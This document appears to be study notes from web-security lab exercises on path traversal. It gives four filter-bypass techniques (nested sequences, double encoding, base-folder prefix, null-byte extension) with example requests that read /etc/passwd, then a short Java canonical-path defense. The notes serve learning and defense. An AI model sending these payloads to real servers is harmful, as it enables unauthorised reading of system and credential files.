## Path Traversal

### Use case 1
You might be able to use nested traversal sequences, such as `....//` or `....\/`. These revert to simple traversal sequences when the inner sequence is stripped.

Example from Lab:

`GET /image?filename=....//....//....//etc/passwd`

### Use case 2
In some cases where parameters of a `multipart/form-data` request URL sanitization controls are in place. In order to encode `../` can be done using double encoding like: `%2e%2e%2f` and `%252e%252e%252f` respectively

Example from Lab:

`GET /image?filename=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%2fpasswd`

### Use case 3
In some cases may require the user-supplied `filename` to start with the expected base folder, such as `/var/www/images`

Example from Lab:

`GET /image?filename=/var/www/images/../../../etc/passwd HTTP/2`

### Use case 4
It also may require the user-supplied `filename` to end with an expected file extension, such as `.png`. In this case, it might be possible to use a `null` byte to effectively terminate the file path before the required extension. For example: `filename=../../../etc/passwd%00.png`

Example from Lab:

`GET /image?filename=../../../etc/passwd%00.jpg HTTP/2`

## Defenses
- Validate the user input before processing it
- Use canonicalized paths and pass the input into this. 

For example:
```java
File file = new File(BASE_DIRECTORY, userInput);
if (file.getCanonicalPath().startsWith(BASE_DIRECTORY)) {
    // process file
}
```